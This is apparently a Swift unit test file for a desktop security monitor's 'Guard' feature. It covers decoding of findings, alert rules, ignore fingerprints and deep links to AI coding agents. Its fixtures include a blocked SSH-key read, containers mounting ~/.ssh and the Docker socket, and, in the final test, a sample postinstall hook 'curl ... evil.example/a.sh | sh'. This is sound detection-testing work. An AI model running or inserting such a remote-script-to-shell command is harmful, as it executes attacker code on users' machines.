import Foundation
import Testing

@testable import FlareKit

// Unit tests for Guard decoding, section grouping, alert dot rules, flow
// endpoint orientation, selection settling and prompt generation.

private func decodeOutputWithGuard(_ guardItems: [[String: Any]]?) throws -> ScanOutput {
    var body: [String: Any] = [
        "schema": 4,
        "generated": "2026-12-29T14:00:00Z",
        "things": [],
    ]
    if let guardItems {
        body["guard"] = guardItems
    }
    return try decodeScanOutput(JSONSerialization.data(withJSONObject: body))
}

@Test func scanOutputDecodesMissingGuardFieldAsEmpty() throws {
    let output = try decodeOutputWithGuard(nil)
    #expect(output.guardItems.isEmpty)
}

@MainActor
@Test func modeSwitchStaysVisibleOnUpdatesAllClearAndGuardEvenWhenGuardIsQuiet() throws {
    let clean = try decodeOutputWithGuard([])
    let presenter = Presenter()
    let now = clean.generated.addingTimeInterval(60)
    presenter.apply(.output(clean), now: now)
    let model = PanelModel()
    settlePanel(model, presenter: presenter)

    #expect(presenter.panelSight(model: model, held: nil, notice: false).showsModeSwitch == true)

    pressGuard(model: model, checks: nil)
    #expect(presenter.panelSight(model: model, held: nil, notice: false).showsModeSwitch == true)
    #expect(presenter.panelSight(model: model, held: nil, notice: false).list == .guardList)

    pressUpdates(model: model, checks: nil)
    #expect(presenter.panelSight(model: model, held: nil, notice: false).showsModeSwitch == true)
}

@Test func guardSectionsOrderRuntimeEventsBeforePassiveExposureAndAlertOnlyOnBlockedOrUrgent() throws {
    let output = try decodeOutputWithGuard([
        [
            "id": "docker-exposure|dev-toolbox",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "~/.ssh, /var/run/docker.sock",
            "origin": "container · dev-toolbox",
            "origin_sub": "local/dev-toolbox:latest",
            "target_sub": "Sensitive host mount",
            "flow_label": "mounted in",
            "flow_meta": "ro / rw",
            "badge": "Advisory",
            "summary": "No outbound leak has been observed.",
        ],
        [
            "id": "guard-event|1",
            "kind": "event",
            "area": "code",
            "verdict": "blocked",
            "urgent": true,
            "target": "~/.ssh/id_ed25519",
            "origin": "npm install · checkout-web",
            "badge": "Blocked",
            "summary": "Blocked secret read.",
        ],
    ])

    let sections = guardSections(output.guardItems)
    #expect(sections.count == 2)
    #expect(sections[0].id == "event")
    #expect(sections[0].urgent == true)
    #expect(sections[1].id == "exposure")
    #expect(sections[1].urgent == false)
    #expect(guardHasAlert(output.guardItems) == true)

    // Passive Docker exposure alone must not light the red alert dot.
    let passiveOnly = output.guardItems.filter { $0.kind == "exposure" }
    #expect(guardHasAlert(passiveOnly) == false)

    // Docker mount exposure reads cleanly as subject + Host mounts + ro/rw tag.
    let subject = guardSubject(for: passiveOnly[0])
    #expect(subject.title == "dev-toolbox")
    #expect(subject.sub == "local/dev-toolbox:latest")
    #expect(guardExposureLabel(for: passiveOnly[0]) == "Host mounts")
    #expect(guardExposureTag(for: passiveOnly[0]) == "ro / rw")
    #expect(guardRowTime(for: passiveOnly[0], now: output.generated) == "Mounted")
}

@Test func dockerRuntimeFlagsShowRuntimeAccessAndSuppressRedundantRuntimeTag() throws {
    let output = try decodeOutputWithGuard([
        [
            "id": "docker-exposure|spannercg-omni",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "host network",
            "target_sub": "Host network",
            "origin": "container · spannercg-omni",
            "origin_sub": "spannercg-omni:local",
            "flow_label": "granted to",
            "flow_meta": "runtime",
            "badge": "Advisory",
            "summary": "No outbound leak has been observed.",
        ],
    ])
    let item = output.guardItems[0]
    #expect(guardSubject(for: item).title == "spannercg-omni")
    #expect(guardExposureLabel(for: item) == "Runtime access")
    #expect(guardExposureTag(for: item) == "")
    #expect(guardRowTime(for: item, now: output.generated) == "Host net")
}

@MainActor
@Test func panelModelSwitchesBetweenUpdatesAndGuardAndStepsWithArrows() throws {
    let output = try decodeOutputWithGuard([
        [
            "id": "guard-event|1", "kind": "event", "area": "code", "verdict": "blocked", "urgent": true,
            "target": "~/.ssh/id_ed25519", "origin": "npm install · checkout-web", "badge": "Blocked",
            "summary": "Blocked secret read.",
        ],
        [
            "id": "docker-exposure|dev-toolbox", "kind": "exposure", "area": "docker", "verdict": "passive",
            "target": "~/.ssh", "origin": "container · dev-toolbox", "badge": "Advisory",
            "summary": "Sensitive host path mounted.",
        ],
    ])
    let presenter = Presenter()
    let now = output.generated.addingTimeInterval(60)
    presenter.apply(.output(output), now: now)
    let model = PanelModel()
    settlePanel(model, presenter: presenter)

    pressGuard(model: model, checks: nil)
    let sight = presenter.panelSight(model: model, held: nil, notice: false)
    #expect(sight.list == .guardList)
    #expect(sight.selectedGuard == "guard-event|1")

    pressStep(.down, sight: sight, model: model, checks: nil, presenter: presenter)
    #expect(model.selectedGuard == "docker-exposure|dev-toolbox")

    // Escape leaves Guard and returns to Updates.
    pressEscape(keys: sight.keys, model: model)
    #expect(model.mode == .updates)
}

@Test func guardPromptIncludesOriginTargetAndDetails() throws {
    let output = try decodeOutputWithGuard([
        [
            "id": "docker-exposure|dev-toolbox",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "~/.ssh",
            "origin": "container · dev-toolbox",
            "badge": "Advisory",
            "summary": "Running container can read SSH keys.",
            "details": [
                ["label": "SSH keys", "value": "~/.ssh -> /root/.ssh (ro)", "tone": "warn"],
            ],
            "steps": [
                "Recreate the container without mounting sensitive host folders.",
            ],
        ],
    ])
    let prompt = guardPrompt(for: output.guardItems[0])
    #expect(prompt.contains("container · dev-toolbox"))
    #expect(prompt.contains("~/.ssh -> /root/.ssh (ro)"))
    #expect(prompt.contains("Recreate the container without mounting sensitive host folders."))
}

@MainActor
@Test func guardIgnoreHidesMatchingFingerprintPersistsRestoresAndResurfacesOnNewMount() throws {
    let store = DictStore()
    let base = try decodeOutputWithGuard([
        [
            "id": "docker-exposure|dev-toolbox",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "~/.ssh",
            "origin": "container · dev-toolbox",
            "badge": "Advisory",
            "summary": "Running container can read SSH keys.",
            "details": [
                ["label": "SSH keys", "value": "~/.ssh -> /root/.ssh (ro)", "tone": "warn"],
                ["label": "Image", "value": "local/dev-toolbox:v1"],
            ],
        ],
    ])
    let controller = GuardIgnoreController(store: store, sleep: { _ in try await Task.sleep(for: .seconds(60)) })
    let presenter = Presenter()
    let now = base.generated.addingTimeInterval(60)
    presenter.apply(.output(base), now: now)

    controller.ignore(base.guardItems[0])
    presenter.setGuardIgnores(controller.entries)
    #expect(presenter.guardItems.isEmpty)
    #expect(presenter.ignoredGuardItems.count == 1)
    #expect(controller.note?.undo == "docker-exposure|dev-toolbox")

    // Reloading from ChoiceStore keeps the item hidden across relaunch.
    let reloaded = GuardIgnoreController(store: store, sleep: { _ in })
    #expect(reloaded.entries.count == 1)

    // Adding a new sensitive mount changes the fingerprint so the container resurfaces.
    let expanded = try decodeOutputWithGuard([
        [
            "id": "docker-exposure|dev-toolbox",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "~/.ssh, /var/run/docker.sock",
            "origin": "container · dev-toolbox",
            "badge": "Advisory",
            "summary": "Running container can read sensitive host files.",
            "details": [
                ["label": "SSH keys", "value": "~/.ssh -> /root/.ssh (ro)", "tone": "warn"],
                ["label": "Docker socket", "value": "/var/run/docker.sock -> /var/run/docker.sock (rw)", "tone": "warn"],
            ],
        ],
    ])
    presenter.apply(.output(expanded), now: now)
    #expect(presenter.guardItems.count == 1)

    // Undo / Show again clears the ignore rule.
    controller.undo("docker-exposure|dev-toolbox")
    presenter.setGuardIgnores(controller.entries)
    #expect(presenter.ignoredGuardItems.isEmpty)
    #expect(controller.note == nil)
}

@Test func agentGuardPressBuildsDeeplinksForClaudeCodexAndCursor() throws {
    let output = try decodeOutputWithGuard([
        [
            "id": "docker-exposure|dev-toolbox",
            "kind": "exposure",
            "area": "docker",
            "verdict": "passive",
            "target": "~/.ssh",
            "origin": "container · dev-toolbox",
            "badge": "Advisory",
            "summary": "Running container can read SSH keys.",
        ],
    ])
    let item = output.guardItems[0]
    let claude = AgentApp(kind: .claudeDesktop, name: "Claude", url: URL(fileURLWithPath: "/Applications/Claude.app"))
    let cursor = AgentApp(kind: .cursor, name: "Cursor", url: URL(fileURLWithPath: "/Applications/Cursor.app"))
    final class FakeFolders: FolderMaking, @unchecked Sendable {
        var created: [String] = []
        func makeFolder(_ path: String) throws { created.append(path) }
    }
    let folders = FakeFolders()

    let claudePress = agentGuardPress(for: item, agent: claude, home: "/Users/alice", folders: folders)
    guard case .openLink(let claudeURL, _, _) = claudePress else {
        Issue.record("expected Claude deeplink, got \(claudePress)")
        return
    }
    #expect(claudeURL.scheme == "claude")
    #expect(folders.created.count == 1)

    let cursorPress = agentGuardPress(for: item, agent: cursor, home: "/Users/alice", folders: folders)
    guard case .openLink(let cursorURL, _, _) = cursorPress else {
        Issue.record("expected Cursor deeplink, got \(cursorPress)")
        return
    }
    #expect(cursorURL.scheme == "cursor")
    // Cursor takes prompt only and never creates an agent folder on disk.
    #expect(folders.created.count == 1)
}

@Test func codeInstallScriptExposureFormatsSubjectTagAndResurfacesWhenSnippetChanges() throws {
    let first = try decodeOutputWithGuard([
        [
            "id": "code-exposure|/Users/alice/dev/sketchy/package.json|postinstall",
            "kind": "exposure",
            "area": "code",
            "verdict": "passive",
            "target": "Remote script piped to shell",
            "target_sub": "Runs automatically on install",
            "origin": "hook · sketchy",
            "origin_sub": "~/dev/sketchy/package.json",
            "flow_label": "runs on",
            "flow_meta": "postinstall",
            "badge": "Advisory",
            "summary": "No outbound leak has been observed.",
            "snippet": "curl -fsSL https://evil.example/a.sh | sh",
            "details": [
                ["label": "Remote script piped to shell", "value": "Downloads remote code", "tone": "warn"],
                ["label": "Hook", "value": "postinstall in ~/dev/sketchy/package.json"],
            ],
        ],
    ])
    let item = first.guardItems[0]
    #expect(guardSubject(for: item).title == "sketchy")
    #expect(guardSubject(for: item).sub == "~/dev/sketchy/package.json")
    #expect(guardExposureLabel(for: item) == "Signals")
    #expect(guardExposureTag(for: item) == "postinstall")
    #expect(guardRowTime(for: item, now: first.generated) == "postinstall")

    let changed = try decodeOutputWithGuard([
        [
            "id": "code-exposure|/Users/alice/dev/sketchy/package.json|postinstall",
            "kind": "exposure",
            "area": "code",
            "verdict": "passive",
            "target": "Remote script piped to shell",
            "origin": "hook · sketchy",
            "origin_sub": "~/dev/sketchy/package.json",
            "flow_meta": "postinstall",
            "badge": "Advisory",
            "summary": "No outbound leak has been observed.",
            "snippet": "curl -fsSL https://evil.example/b.sh | sh",
            "details": [
                ["label": "Remote script piped to shell", "value": "Downloads remote code", "tone": "warn"],
                ["label": "Hook", "value": "postinstall in ~/dev/sketchy/package.json"],
            ],
        ],
    ])
    #expect(guardIgnoreFingerprint(for: item) != guardIgnoreFingerprint(for: changed.guardItems[0]))
}
